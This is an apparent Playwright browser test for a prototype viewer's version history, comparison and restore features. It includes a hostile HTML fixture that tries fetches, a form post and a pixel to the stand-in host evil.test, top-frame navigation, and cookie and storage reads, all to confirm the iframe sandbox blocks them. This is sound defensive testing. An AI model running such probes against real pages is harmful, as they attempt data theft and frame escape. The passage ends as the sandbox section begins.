// Prototype versions and comparison (scripts/h5-shell/Prototypes.jsx, PrototypeVersions.jsx, PrototypeCompare.jsx, prototypes-model.mjs), in real Chromium. The page is
// the real built page; /api/prototypes is the real router (routes/prototype.js) over a real service in a temp folder, reached through the route mock.
// See "Versions and comparison" in docs/design/prototypes.md.
// - 1440x900: the history panel (a row per version, newest first, Latest, message, who, screens); a tap on a row shows that older version read-only ("Version N of M",
//   Back to latest, no comment mode, its comments as pins); "Version N is available" when a push arrives while an older one is shown; Compare with latest from a row
//   and "Compare..." with two choices; side by side (two sandboxed frames, synced scroll and synced navigation); the slider (drag, keys); the chips marked added,
//   removed, changed, unchanged; Restore (a new version, the capsule, a conflict); the sandbox of the compare frames.
// - 390x844 (touch): the history in the bottom sheet, the slider as the only mode, dragging the divider with a finger (also with reduced motion), tap targets of 44px.
// H5_SHOT_DIR=<dir> saves the screenshots (3x on the phone).
const { chromium } = require('playwright');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const http = require('node:http');
const assert = require('node:assert/strict');
const express = require('express');
const { createPrototypeService } = require('../services/prototype');
const { createPrototypeBackend } = require('../services/prototype-home');
const { createPrototypeRouter } = require('../routes/prototype');
const { activityStreamMock } = require('./h5-activity-stream-mock.cjs');
const root = path.resolve(__dirname, '..');
const ORIGIN = 'http://h5.test';
const TYPES = { '.js': 'application/javascript', '.css': 'text/css', '.html': 'text/html' };
const SHOTS = process.env.H5_SHOT_DIR || '';
const SAMPLE = path.join(root, 'test-support', 'prototype-sample');
const pageErrors = [];
const ME = { instanceId: 'engine-a', taskId: 1, terminalId: 'c1' };

const TASKS = [{ id: 1, title: 'Fix login', status: 'doing', work_dir: '/work/fix-login' }];
const TERMINALS = { 1: [{ terminal_id: 'c1', title: 'Claude: login fix', agent: 'claude' }] };

const sampleScreens = () => JSON.parse(fs.readFileSync(path.join(SAMPLE, 'screens.json'), 'utf8')).screens.map(item => ({ id: item.id, name: item.name, html: fs.readFileSync(path.join(SAMPLE, `${item.id}.html`), 'utf8') }));
const sampleCss = () => fs.readFileSync(path.join(SAMPLE, 'style.css'), 'utf8');

// A screen that tries everything a hostile screen could: the answers are written into its own body, and into a global the test reads through a go message.
const HOSTILE = `<!doctype html><title>Hostile</title><body><p id="out">running</p><button data-go="safe" id="go">Go</button><img id="ext" src="http://evil.test/pixel.png" alt="">
<form id="f" action="http://evil.test/post" method="post"><input name="a" value="b"><button id="send">Send</button></form>
<script>
const results = {};
const done = [];
const note = (name, value) => { results[name] = value; };
try { fetch('http://evil.test/x').then(() => note('fetch', 'ok'), () => note('fetch', 'blocked')); } catch (error) { note('fetch', 'blocked'); }
try { const x = new XMLHttpRequest(); x.open('GET', 'http://evil.test/x'); x.onerror = () => note('xhr', 'blocked'); x.onload = () => note('xhr', 'ok'); x.send(); } catch (error) { note('xhr', 'blocked'); }
try { note('parent', String(window.parent.document.title)); } catch (error) { note('parent', 'blocked'); }
try { top.location.href = 'http://evil.test/top'; note('top', 'ok'); } catch (error) { note('top', 'blocked'); }
try { note('cookie', document.cookie === '' ? 'empty' : 'read'); } catch (error) { note('cookie', 'blocked'); }
try { note('storage', String(localStorage.length)); } catch (error) { note('storage', 'blocked'); }
try { const w = window.open('http://evil.test/pop'); note('popup', w ? 'ok' : 'blocked'); } catch (error) { note('popup', 'blocked'); }
try { document.getElementById('f').submit(); note('form', 'ok'); } catch (error) { note('form', 'blocked'); }
const ext = document.getElementById('ext');
ext.addEventListener('load', () => note('img', 'loaded'));
ext.addEventListener('error', () => note('img', 'blocked'));
setTimeout(() => { document.getElementById('out').textContent = JSON.stringify(results); document.body.setAttribute('data-results', JSON.stringify(results)); }, 1200);
</script>`;

function listen(app) { return new Promise(resolve => { const server = http.createServer(app); server.listen(0, '127.0.0.1', () => resolve(server)); }); }

async function startApi() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'proto-browser-'));
  const service = createPrototypeService({ dataDir: dir, log: () => {} });
  const backend = createPrototypeBackend({ service });
  const sent = [];
  const messages = {
    send: async (caller, body) => { sent.push(body); return { run_id: 'sm_0123456789abcdef', state: 'waiting', target: { engine: 'T01', task_id: 1, terminal_id: 'c1', task_title: 'Fix login', title: 'Claude: login fix' } }; },
    status: async () => ({ state: 'sent' }),
    list: async () => ({ engines: [{ name: 'T01', instance_id: 'engine-a', online: true }], sessions: [
      { target: 'engine-a/1:c1', engine: 'T01', instance_id: 'engine-a', task_id: 1, terminal_id: 'c1', task_title: 'Fix login', title: 'Claude: login fix', agent: 'claude', state: 'idle' },
      { target: 'engine-a/1:c2', engine: 'T01', instance_id: 'engine-a', task_id: 1, terminal_id: 'c2', task_title: 'Fix login', title: 'Claude: second', agent: 'claude', state: 'idle' }] }),
  };
  const app = express();
  app.use('/api/prototypes', createPrototypeRouter({ backend, page: { messages: () => messages, owner: () => 'owner' } }));
  const server = await listen(app);
  return { base: `http://127.0.0.1:${server.address().port}`, server, service, sent, dir };
}
const call = async (api, method, url, body) => {
  const res = await fetch(`${api.base}/api/prototypes${url}`, { method, headers: body === undefined ? {} : { 'Content-Type': 'application/json' }, body: body === undefined ? undefined : JSON.stringify(body) });
  const text = await res.text();
  return { status: res.status, body: text ? JSON.parse(text) : null };
};

async function openPage(browser, api, { viewport, touch = false, learn = true, reduced = false }) {
  const context = await browser.newContext({ viewport, ...(reduced ? { reducedMotion: 'reduce' } : {}), ...(touch ? { isMobile: true, hasTouch: true } : {}), ...(SHOTS ? { deviceScaleFactor: touch ? 3 : 1 } : {}) });
  const page = await context.newPage();
  page.on('pageerror', error => pageErrors.push(error.message));
  const requests = [];
  page.on('request', request => requests.push(request.url()));
  await page.addInitScript(() => {
    if (window.top !== window) return; // the sandboxed screens get the page's mocks too (init scripts run in every frame): they have no localStorage
    localStorage.setItem('h5-columns', JSON.stringify({ on: false }));
    window.sockets = [];
    window.WebSocket = class {
      constructor(url) { this.url = url; this.readyState = 0; this.sent = []; window.sockets.push(this); setTimeout(() => { this.readyState = 1; this.onopen?.(); }, 0); }
      send(data) { this.sent.push(typeof data === 'string' ? data : new TextDecoder().decode(data)); }
      close() { this.readyState = 3; }
    };
    window.WebSocket.OPEN = 1; window.WebSocket.CONNECTING = 0;
    window.EventSource = class extends EventTarget {
      constructor(url) { super(); this.url = url; this.readyState = 0; setTimeout(() => { this.readyState = 1; const event = new Event('open'); this.onopen?.(event); this.dispatchEvent(event); }, 50); }
      close() { this.readyState = 2; }
    };
  });
  await page.addInitScript(() => { // the animations of ours ("h5-motion:<kind>", motion.mjs) that the page starts, for the motion checks
    if (window.top !== window) return;
    const animate = Element.prototype.animate;
    window.motionSeen = [];
    Element.prototype.animate = function record(keyframes, options) { const animation = animate.call(this, keyframes, options); window.motionSeen.push({ animation, target: this.id || '' }); return animation; };
  });
  await page.addInitScript(`if (window.top === window) (${activityStreamMock.toString()})();`); // not in the sandboxed screens: their fetch must be the browser's own
  await page.route(`${ORIGIN}/**`, async route => {
    const url = new URL(route.request().url());
    const p = url.pathname;
    const method = route.request().method();
    const json = (body, status = 200) => route.fulfill({ status, contentType: 'application/json', body: JSON.stringify(body) });
    if (p === '/h5') return route.fulfill({ contentType: 'text/html', body: fs.readFileSync(path.join(root, 'public/h5.html'), 'utf8') });
    if (/^\/(js|css|vendor)\//.test(p)) {
      const file = path.join(root, 'public', p);
      if (!fs.existsSync(file)) return route.fulfill({ status: 404, body: '' });
      return route.fulfill({ contentType: TYPES[path.extname(p)] || 'text/plain', body: fs.readFileSync(file) });
    }
    if (p.startsWith('/api/prototypes')) {
      const body = route.request().postData();
      const res = await fetch(`${api.base}${p}${url.search}`, { method, headers: body ? { 'Content-Type': 'application/json' } : {}, body: body || undefined });
      return route.fulfill({ status: res.status, contentType: 'application/json', body: await res.text() });
    }
    if (p === '/api/learn/enabled') return json({ enabled: learn });
    if (p === '/api/remote-servers') return json([]);
    if (p === '/api/tasks' && method === 'GET') return json(TASKS);
    if (p === '/api/task-groups') return json([{ key: 'doing', name: 'In progress', sort_order: 1 }]);
    if (p === '/api/tasks/terminal-activity') return json({ 1: { c1: 'running' } });
    if (p === '/api/tasks/terminal-subagents') return json({});
    const terminals = p.match(/^\/api\/tasks\/(\d+)\/terminals$/);
    if (terminals && method === 'GET') return json(TERMINALS[terminals[1]] || []);
    if (/\/terminal\/(ack|control)$/.test(p)) return json({ success: true });
    if (p === '/api/attention' && method === 'GET') return json({ items: [], host: 'T01' });
    if (p === '/api/system/version') return json({ instance_id: 'engine-a', version: '1.0.0' });
    return json({ error: 'not mocked' }, 404);
  });
  await page.goto(`${ORIGIN}/h5`);
  await page.waitForFunction(() => window.H5UI && window.H5UI.get().ready !== false, null, { timeout: 15000 }).catch(() => {});
  return { context, page, requests };
}

const shot = async (page, name) => { if (SHOTS) { await page.waitForTimeout(500); fs.mkdirSync(SHOTS, { recursive: true }); await page.screenshot({ path: path.join(SHOTS, `${name}.png`) }); } };
const frameOf = page => page.frameLocator('iframe.h5-proto-screen');
const text = (page, selector) => page.locator(selector).first().innerText();
const rect = (page, selector) => page.locator(selector).first().evaluate(el => { const r = el.getBoundingClientRect(); return { x: Math.round(r.x), y: Math.round(r.y), w: Math.round(r.width), h: Math.round(r.height) }; });
// The drawer is open at the start of a phone page with no session shown; open it when it is not.
async function openDrawer(page) {
  await page.waitForTimeout(500);
  if (!(await page.locator('#h5-tasks .MuiDrawer-paper').isVisible())) await page.locator('#h5-open-tasks').tap();
  await page.locator('#h5-tasks .MuiDrawer-paper').waitFor({ state: 'visible' });
  await page.waitForTimeout(400);
}
// The ids of the animations of ours the page has started so far ("h5-motion:page-in"), each with the id of its element.
const motionOf = page => page.evaluate(() => window.motionSeen.map(({ animation, target }) => `${animation.id}@${target}`).filter(id => id.startsWith('h5-motion:')));
// The hit box of an element, as a tap would reach it ("Phone touch targets" in docs/design/page-bundles-and-tests.md): from its centre, the browser is asked what each point
// along the horizontal and the vertical line would hit, to the first point that is not the element (or inside it). Cut off by the screen edge or a neighbour counts.
const hitBoxes = (page, selector) => page.locator(selector).evaluateAll(list => list.map(el => {
  const box = el.getBoundingClientRect();
  const cx = box.left + box.width / 2; const cy = box.top + box.height / 2;
  const owns = (x, y) => { if (x < 0 || y < 0 || x >= innerWidth || y >= innerHeight) return false; const hit = document.elementFromPoint(x, y); return Boolean(hit) && el.contains(hit); };
  const walk = (dx, dy) => { let n = 0; for (let i = 0.5; i <= 80; i += 0.5) { if (!owns(cx + dx * i, cy + dy * i)) break; n = i; } return n; };
  return { w: walk(-1, 0) + walk(1, 0), h: walk(0, -1) + walk(0, 1) };
}));
const assertTargets = async (page, selector, what) => {
  await page.waitForTimeout(600); // a sheet or a page that is still moving is not under its tap targets yet
  const boxes = await hitBoxes(page, selector);
  assert.ok(boxes.length > 0, `${what}: found`);
  for (const box of boxes) assert.ok(box.w >= 43.5 && box.h >= 43.5, `${what}: a tap target of at least 44 x 44px, got ${JSON.stringify(box)}`);
};
async function screenName(page) { return page.locator('iframe.h5-proto-screen').getAttribute('title'); }

const tall = html => html.replace('</body>', '<div style="height:2400px"></div></body>');
const ORDERS = '<!doctype html><title>Orders</title><body><h1>Orders</h1><button data-go="home" id="to-home">Menu</button></body>';
const noteText = (page, text) => page.waitForFunction(wanted => [...document.querySelectorAll('*')].some(el => el.children.length === 0 && (el.textContent || '').includes(wanted)), text, { timeout: 25000 }).catch(async error => {
  const seen = await page.evaluate(() => (document.getElementById('h5-notices-host') || document.body).innerText.slice(0, 600)).catch(() => '');
  throw new Error(`${error.message} (waiting for "${text}"; the notices say: ${JSON.stringify(seen)})`);
});
const titleOf = (page, side) => page.locator(`iframe.h5-proto-compare-screen[data-side="${side}"]`).getAttribute('title');
const compareFrame = (page, side) => page.frameLocator(`iframe.h5-proto-compare-screen[data-side="${side}"]`);

// Four versions of "Corner Coffee": 1 the sample, 2 a louder greeting (a tall home) and an Orders screen, 3 without the cart, 4 warmer css. Pushed through the service so
// that `by` is the session of the agent (version 3 is a push of the person: no `by`).
async function makeHistory(api) {
  const made = (await call(api, 'POST', '', { title: 'Corner Coffee', description: 'Order a coffee', device: 'phone', createdBy: ME })).body;
  const id = made.id;
  const sample = sampleScreens();
  const css = sampleCss();
  await api.service.push(id, { screens: sample, css, start: 'home', message: 'first draft' }, { by: ME });
  const second = [...sample.map(screen => (screen.id === 'home' ? { ...screen, html: tall(screen.html.replace('Good morning, Mia.', 'GOOD MORNING, MIA!!')) } : screen)), { id: 'orders', name: 'Orders', html: ORDERS }];
  await api.service.push(id, { screens: second, css, start: 'home', message: 'Bigger greeting and an orders screen' }, { by: ME });
  await call(api, 'POST', `/${id}/comments`, { screen: 'home', x: 0.4, y: 0.1, text: 'The greeting is too loud' }); // made on version 2
  const third = second.filter(screen => screen.id !== 'cart');
  await api.service.push(id, { screens: third, css, start: 'home', message: 'Drop the cart' }, { by: null });
  await api.service.push(id, { screens: third, css: `${css}\nbody { background: #fffaf0; }`, start: 'home', message: 'Warmer background' }, { by: ME });
  return { id, second, third, css };
}

(async () => {
  const api = await startApi();
  const browser = await chromium.launch({ headless: true, ...(process.env.CHROME_PATH ? { executablePath: process.env.CHROME_PATH } : {}) });
  try {
    // ── 1440x900 ──
    {
      const { id, third, css } = await makeHistory(api);
      const { context, page, requests } = await openPage(browser, api, { viewport: { width: 1440, height: 900 } });
      await page.goto(`${ORIGIN}/h5?proto=${id}`);
      await page.locator('iframe.h5-proto-screen').waitFor({ state: 'visible', timeout: 20000 });
      assert.equal((await text(page, '#h5-proto-version-button')).trim(), 'Version 4', 'the title says the version, as a button');

      // The history: the title's Version button opens a side panel.
      await page.locator('#h5-proto-version-button').click();
      await page.locator('#h5-proto-versions-panel').waitFor({ state: 'visible' });
      assert.equal((await rect(page, '#h5-proto-versions-panel')).w, 360, 'a 360px side panel like the comments panel');
      const rows = await page.locator('.h5-proto-version').evaluateAll(list => list.map(el => ({ n: el.dataset.version, latest: el.hasAttribute('data-latest'), text: el.innerText })));
      assert.deepEqual(rows.map(row => row.n), ['4', '3', '2', '1'], 'newest first');
      assert.equal(rows[0].latest, true);
      assert.match(rows[0].text, /Version 4\s*Latest/);
      assert.match(rows[0].text, /Warmer background/);
      assert.match(rows[0].text, /Fix login \/ Claude: login fix · just now · 3 screens/, 'who pushed it (the agent session), when, how many screens');
      assert.match(rows[1].text, /Drop the cart/);
      assert.match(rows[1].text, /You · just now · 3 screens/, 'a push without a session is the person');
      assert.match(rows[2].text, /4 screens/);
      assert.match(rows[3].text, /first draft/);
      assert.equal(await page.locator('.h5-proto-version[data-latest] .h5-proto-version-more').count(), 0, 'no menu on the latest');
      assert.equal(await page.locator('.h5-proto-version-latest').count(), 1);
      await shot(page, 'history-1440');

      // An older version is shown read-only.
      await page.locator('.h5-proto-version[data-version="2"] > .MuiListItemButton-root').click();
      await page.locator('#h5-proto-old-bar').waitFor({ state: 'visible' });
      assert.equal((await text(page, '#h5-proto-old-title')).trim(), 'Version 2 of 4');
      assert.equal((await text(page, '#h5-proto-version-button')).trim(), 'Version 2 of 4');
      await page.waitForFunction(() => document.querySelector('.h5-proto-chip[data-screen="orders"]'));
      assert.equal(await page.locator('.h5-proto-chip').count(), 4, 'the four screens of version 2');
      assert.match(await frameOf(page).locator('body').innerText(), /GOOD MORNING, MIA/);
      assert.equal(await page.locator('#h5-proto-comment').isDisabled(), true, 'no comment mode on an older version');
      assert.equal(await page.locator('.h5-proto-version[data-version="2"] .MuiListItemButton-root').getAttribute('aria-current'), 'true');
      await shot(page, 'old-version-1440');
      // Its comments can be shown, read-only.
      assert.match(await text(page, '#h5-proto-old-comments'), /Comments \(1\)/);
      await page.locator('#h5-proto-old-comments').click();
      await page.locator('.h5-proto-pin[data-comment="c1"]').waitFor({ state: 'visible' });
      await page.locator('.h5-proto-pin[data-comment="c1"]').click();
      await page.locator('#h5-proto-pin-note').waitFor({ state: 'visible' });
      assert.match(await text(page, '#h5-proto-pin-note'), /The greeting is too loud/);
      await page.keyboard.press('Escape');
      await page.locator('#h5-proto-pin-note').waitFor({ state: 'detached' });
      // Back to latest.
      await page.locator('#h5-proto-old-back').click();
      await page.locator('#h5-proto-old-bar').waitFor({ state: 'detached' });
      assert.equal((await text(page, '#h5-proto-version-button')).trim(), 'Version 4');
      assert.equal(await page.locator('.h5-proto-chip').count(), 3);

      // Compare with latest, from the row's menu: the default is side by side on a computer.
      await page.locator('.h5-proto-version[data-version="1"] .h5-proto-version-more').click();
      await page.locator('#h5-proto-version-compare').click();
      await page.locator('#h5-proto-compare-stage').waitFor({ state: 'visible' });
      await page.locator('iframe.h5-proto-compare-screen[data-side="b"]').waitFor({ state: 'visible' });
      assert.equal(await page.locator('#h5-proto-compare-stage').getAttribute('data-mode'), 'side');
      assert.match(await text(page, '#h5-proto-compare-subtitle'), /Version 1 and version 4/);
      assert.equal(await page.locator('iframe.h5-proto-compare-screen').count(), 2, 'the same screen of both versions');
      assert.deepEqual(await page.locator('iframe.h5-proto-compare-screen').evaluateAll(list => list.map(el => el.getAttribute('sandbox'))), ['allow-scripts', 'allow-scripts'], 'both sandboxed like the viewer');
      assert.equal(await page.locator('.h5-proto-compare-label').count(), 2);
      assert.match(await text(page, '.h5-proto-compare-label[data-side="a"]'), /A\s*Version 1/);
      assert.match(await text(page, '.h5-proto-compare-label[data-side="b"]'), /B\s*Version 4/);
      const frames = await page.locator('.h5-proto-frame').evaluateAll(list => list.map(el => ({ d: el.dataset.device, s: el.dataset.scale })));
      assert.deepEqual(frames.map(item => item.d), ['phone', 'phone'], 'two frames of the same device');
      assert.equal(frames[0].s, frames[1].s, 'one scale for both');
      assert.equal((await titleOf(page, 'a')).startsWith('Menu'), true);
      const marks = await page.locator('.h5-proto-compare-chip').evaluateAll(list => list.map(el => `${el.dataset.screen}:${el.dataset.status}`));
      assert.deepEqual(marks, ['home:changed', 'detail:changed', 'orders:added', 'cart:removed'], 'B screens in order, then the removed ones');
      await shot(page, 'compare-side-1440');
      // The slider on a computer.
      await page.locator('#h5-proto-compare-slider').click();
      const handle = page.locator('#h5-proto-slider-handle');
      await handle.waitFor({ state: 'visible' });
      assert.equal(await page.locator('#h5-proto-compare-stage').getAttribute('data-mode'), 'slider');
      assert.equal(await handle.getAttribute('aria-label'), 'Comparison divider');
      assert.equal(await handle.getAttribute('aria-valuenow'), '50');
      const screenBox = await page.locator('.h5-proto-slider-frame .h5-proto-screen-box').boundingBox();
      const grip = await handle.boundingBox();
      await page.mouse.move(grip.x + grip.width / 2, grip.y + grip.height / 2);
      await page.mouse.down();
      await page.mouse.move(screenBox.x + screenBox.width * 0.3, grip.y + 40, { steps: 6 });
      await page.mouse.up();
      const dragged = Number(await handle.getAttribute('aria-valuenow'));
      assert.ok(Math.abs(dragged - 30) <= 2, `the divider followed the pointer: ${dragged}`);
      assert.match(await page.locator('.h5-proto-compare-over').evaluate(el => getComputedStyle(el).clipPath), /inset\(0px 0px 0px /, 'B is clipped from the divider');
      await handle.focus();
      await page.keyboard.press('ArrowRight');
      assert.equal(Number(await handle.getAttribute('aria-valuenow')), dragged + 5, 'a key moves it by 5%');
      await page.keyboard.press('ArrowLeft');
      await page.keyboard.press('ArrowLeft');
      assert.equal(Number(await handle.getAttribute('aria-valuenow')), dragged - 5);
      await shot(page, 'compare-slider-1440');
      // Both iframes stay in one frame, each sandboxed.
      assert.equal(await page.locator('.h5-proto-slider-frame iframe').count(), 2);
      await page.locator('#h5-proto-compare-back').click();
      await page.locator('#h5-proto-compare-stage').waitFor({ state: 'detached' });
      await page.locator('#h5-proto-versions-panel').waitFor({ state: 'visible' }); // the history is back with the viewer

      // "Compare...": two choices, the previous and the latest to start with.
      await page.locator('#h5-proto-compare-open').click();
      await page.locator('#h5-proto-compare-dialog').waitFor({ state: 'visible' });
      assert.equal(await page.locator('#h5-proto-compare-a').inputValue(), '3');
      assert.equal(await page.locator('#h5-proto-compare-b').inputValue(), '4');
      await page.locator('#h5-proto-compare-b').selectOption('3');
      assert.equal(await page.locator('#h5-proto-compare-go').isDisabled(), true, 'two different versions');
      await page.locator('#h5-proto-compare-a').selectOption('2');
      await shot(page, 'compare-dialog-1440');
      // Record what the screens report to the page (the page's own listener, added when the compare view mounts, runs after this one for the same message,
      // so a report seen here from a later task on has been handled): the sync of the other way round needs the page to know where the other frame is.
      await page.evaluate(() => {
        window.__protoMetas = [];
        window.addEventListener('message', event => { if (event.data && event.data.type === 'tagent-proto-meta') window.__protoMetas.push({ source: event.source, scrollY: event.data.scrollY }); });
      });
      await page.locator('#h5-proto-compare-go').click();
      await page.locator('iframe.h5-proto-compare-screen[data-side="a"]').waitFor({ state: 'visible' });
      assert.match(await text(page, '#h5-proto-compare-subtitle'), /Version 2 and version 3/);
      assert.deepEqual(await page.locator('.h5-proto-compare-chip').evaluateAll(list => list.map(el => `${el.dataset.screen}:${el.dataset.status}`)), ['home:unchanged', 'detail:unchanged', 'orders:unchanged', 'cart:removed']);
      // It opens on the first screen that differs: the removed cart, shown with version 2 alone.
      assert.equal(await page.locator('iframe.h5-proto-compare-screen').count(), 1);
      assert.equal(await page.locator('.h5-proto-compare-missing[data-side="b"]').count(), 1, 'the other side says it is not there');
      assert.match(await text(page, '#h5-proto-compare-note'), /Cart: Only in version 2/);
      await page.locator('.h5-proto-compare-chip[data-screen="home"]').click();
      await page.waitForFunction(() => document.querySelectorAll('iframe.h5-proto-compare-screen').length === 2);

      // Synced scroll: scrolling one frame scrolls the other by the same fraction.
      await compareFrame(page, 'a').locator('body').waitFor({ state: 'attached' });
      await compareFrame(page, 'b').locator('body').waitFor({ state: 'attached' });
      await page.waitForTimeout(400);
      const range = await compareFrame(page, 'a').locator('body').evaluate(() => document.documentElement.scrollHeight - window.innerHeight);
      assert.ok(range > 1000, `a tall screen: ${range}`);
      await compareFrame(page, 'a').locator('body').evaluate(() => window.scrollTo(0, 0.5 * (document.documentElement.scrollHeight - window.innerHeight)));
      await page.waitForFunction(async () => {
        const b = document.querySelector('iframe.h5-proto-compare-screen[data-side="b"]');
        return Boolean(b);
      });
      let other = 0;
      for (let i = 0; i < 40 && other < 1; i += 1) { other = await compareFrame(page, 'b').locator('body').evaluate(() => window.scrollY); if (other < 1) await page.waitForTimeout(100); }
      const aNow = await compareFrame(page, 'a').locator('body').evaluate(() => window.scrollY);
      assert.ok(other > 100 && Math.abs(other - aNow) <= 4, `the other frame followed: a ${aNow}, b ${other}`);
      // The page takes a scroll of the other way round as a change only against the last position it was told of that frame, and a frame tells it from the next
      // animation frame after it scrolled: wait until the page has been told that b is down, else the move back to the top could be merged into that report.
      await page.waitForFunction(() => { const frame = document.querySelector('iframe.h5-proto-compare-screen[data-side="b"]'); return Boolean(frame) && window.__protoMetas.some(meta => meta.source === frame.contentWindow && meta.scrollY > 100); });
      await compareFrame(page, 'b').locator('body').evaluate(() => window.scrollTo(0, 0));
      for (let i = 0; i < 40 && (await compareFrame(page, 'a').locator('body').evaluate(() => window.scrollY)) > 1; i += 1) await page.waitForTimeout(100);
      assert.ok((await compareFrame(page, 'a').locator('body').evaluate(() => window.scrollY)) <= 1, 'and the other way round');
      // Synced navigation: a data-go tap in one frame moves both.
      await compareFrame(page, 'a').locator('[data-go="detail"]').first().click();
      await page.waitForFunction(() => [...document.querySelectorAll('iframe.h5-proto-compare-screen')].every(el => el.title.startsWith('Flat white')));
      assert.equal(await page.locator('.h5-proto-compare-chip[data-screen="detail"]').getAttribute('aria-current'), 'true');
      await compareFrame(page, 'b').locator('[data-go="home"], [data-back]').first().click().catch(() => {});
      await page.locator('.h5-proto-compare-chip[data-screen="orders"]').click();
      await compareFrame(page, 'b').locator('#to-home').click();
      await page.waitForFunction(() => [...document.querySelectorAll('iframe.h5-proto-compare-screen')].every(el => el.title.startsWith('Menu')));
      // A message that does not come from one of the two frames changes nothing.
      await page.evaluate(() => window.postMessage({ type: 'tagent-proto-go', screen: 'cart' }, '*'));
      await page.waitForTimeout(150);
      assert.ok((await titleOf(page, 'a')).startsWith('Menu'));

      // Every mark: versions 1 and 3 (same styles) have all four.
      await page.locator('#h5-proto-compare-back').click();
      await page.locator('#h5-proto-versions-panel').waitFor({ state: 'visible' });
      await page.locator('#h5-proto-compare-open').click();
      await page.locator('#h5-proto-compare-a').selectOption('1');
      await page.locator('#h5-proto-compare-b').selectOption('3');
      await page.locator('#h5-proto-compare-go').click();
      await page.locator('iframe.h5-proto-compare-screen[data-side="b"]').waitFor({ state: 'visible' });
      const chips = await page.locator('.h5-proto-compare-chip').evaluateAll(list => list.map(el => ({ screen: el.dataset.screen, status: el.dataset.status, text: el.innerText.replace(/\s+/g, ' ').trim(), icon: el.querySelectorAll('svg').length, label: el.getAttribute('aria-label') })));
      assert.deepEqual(chips.map(chip => `${chip.screen}:${chip.status}`), ['home:changed', 'detail:unchanged', 'orders:added', 'cart:removed']);
      assert.deepEqual(chips.map(chip => chip.text), ['MenuChanged', 'Flat white', 'OrdersAdded', 'CartRemoved'], 'marked with a word as well as a colour');
      assert.deepEqual(chips.map(chip => chip.icon > 0), [true, false, true, true], 'and an icon (the unchanged one has none)');
      assert.equal(chips[1].label, 'Flat white, Unchanged');
      assert.match(await text(page, '#h5-proto-compare-summary'), /1 changed, 1 added, 1 removed/);
      assert.match(await text(page, '#h5-proto-compare-note'), /Menu: Changed: Screen changed/);
      await shot(page, 'compare-marks-1440');
      // The styles changed: every screen both versions have is changed, with that reason.
      await page.locator('#h5-proto-compare-back').click();
      await page.locator('#h5-proto-versions-panel').waitFor({ state: 'visible' });
      await page.locator('.h5-proto-version[data-version="3"] .h5-proto-version-more').click();
      await page.locator('#h5-proto-version-compare').click();
      await page.locator('iframe.h5-proto-compare-screen[data-side="b"]').waitFor({ state: 'visible' });
      assert.deepEqual(await page.locator('.h5-proto-compare-chip').evaluateAll(list => list.map(el => `${el.dataset.screen}:${el.dataset.status}`)), ['home:changed', 'detail:changed', 'orders:changed']);
      assert.match(await text(page, '#h5-proto-compare-note'), /Menu: Changed: Styles changed/);
      assert.match(await text(page, '#h5-proto-compare-summary'), /3 changed, 0 added, 0 removed · Styles changed/);
      await page.locator('#h5-proto-compare-back').click();

      // Restore: a new version "Restored version N", the capsule, the history keeps the old latest.
      await page.locator('#h5-proto-versions-panel').waitFor({ state: 'visible' });
      await page.locator('.h5-proto-version[data-version="1"] .h5-proto-version-more').click();
      await page.locator('#h5-proto-version-restore').click();
      await noteText(page, 'Restored version 1 as version 5');
      const stored = (await call(api, 'GET', `/${id}`)).body;
      assert.equal(stored.version, 5);
      assert.equal(stored.screens.length, 3, 'the screens of version 1');
      assert.equal(stored.versions[stored.versions.length - 1].message, 'Restored version 1');
      assert.equal(stored.versions.length, 5, 'the old latest stays in the history');
      assert.equal(stored.comments.length, 1, 'comments stay as they are');
      assert.equal((await text(page, '#h5-proto-version-button')).trim(), 'Version 5');
      await page.waitForFunction(() => document.querySelectorAll('.h5-proto-version').length === 5);
      assert.match(await text(page, '.h5-proto-version[data-version="5"]'), /Restored version 1[\s\S]*You/);
      await shot(page, 'restored-1440');
      // A push in between: the restore reports the conflict and nothing is pushed.
      const stale = route => route.abort(); // the page does not hear of the push before the click
      await page.route('**/api/prototypes/*/head', stale);
      await api.service.push(id, { screens: third, css, start: 'home', message: 'someone else' }, { by: ME });
      await page.locator('.h5-proto-version[data-version="2"] .h5-proto-version-more').click();
      await page.locator('#h5-proto-version-restore').click();
      await noteText(page, 'A newer version was pushed. Check the history and try again.');
      assert.equal((await call(api, 'GET', `/${id}`)).body.version, 6, 'no restore was pushed');
      await page.unroute('**/api/prototypes/*/head', stale);
      await page.waitForFunction(() => document.querySelectorAll('.h5-proto-version').length === 6, null, { timeout: 25000 });

      // A new version while an older one is shown: no jump, a capsule with Show.
      await page.locator('.h5-proto-version[data-version="2"] > .MuiListItemButton-root').click();
      await page.locator('#h5-proto-old-bar').waitFor({ state: 'visible' });
      await api.service.push(id, { screens: third, css, start: 'home', message: 'one more' }, { by: ME });
      await noteText(page, 'Version 7 is available');
      assert.equal(await page.locator('#h5-proto-old-bar').count(), 1, 'the older version is still shown');
      assert.match(await text(page, '#h5-proto-old-title'), /Version 2 of 7/);
      await shot(page, 'available-1440');
      await page.locator('.h5-notice-action-button', { hasText: 'Show' }).first().click();
      await page.locator('#h5-proto-old-bar').waitFor({ state: 'detached' });
      assert.equal((await text(page, '#h5-proto-version-button')).trim(), 'Version 7');
      await page.locator('#h5-proto-versions-panel').waitFor({ state: 'visible' });
      // Escape and Back take back the older version / the compare view first.
      await page.locator('.h5-proto-version[data-version="3"] > .MuiListItemButton-root').click();
      await page.locator('#h5-proto-old-bar').waitFor({ state: 'visible' });
      await page.evaluate(() => window.H5UI.actions.closePrototypeViewer());
      await page.locator('#h5-proto-old-bar').waitFor({ state: 'detached' });
      assert.equal(await page.locator('#h5-proto-viewer').count(), 1, 'the viewer stayed open');
      await page.evaluate(() => window.H5UI.actions.closePrototypeViewer());
      await page.locator('#h5-proto-viewer').waitFor({ state: 'detached' });
      assert.ok(!requests.some(url => /evil\.test/.test(url)));
      await context.close();
    }
    assert.ok(!pageErrors.length, `page errors: ${pageErrors.join('; ')}`);

    // ── The sandbox holds in the compare frames ──
    {
      const hostile = (await call(api, 'POST', '', { title: 'Hostile', device: 'phone' })).body;
      await api.service.push(hostile.id, { screens: [{ id: 'safe', html: '<!doctype html><title>Safe</title><p>safe</p>' }], css: 'body{color:red}' });
      await api.service.push(hostile.id, { screens: [{ id: 'safe', html: HOSTILE }], css: 'body{color:red}', message: 'now it tries things' });
      const { context, page, requests } = await openPage(browser, api, { viewport: { width: 1440, height: 900 } });
      await page.goto(`${ORIGIN}/h5?proto=${hostile.id}`);
      await page.locator('#h5-proto-version-button').waitFor({ state: 'visible', timeout: 20000 });
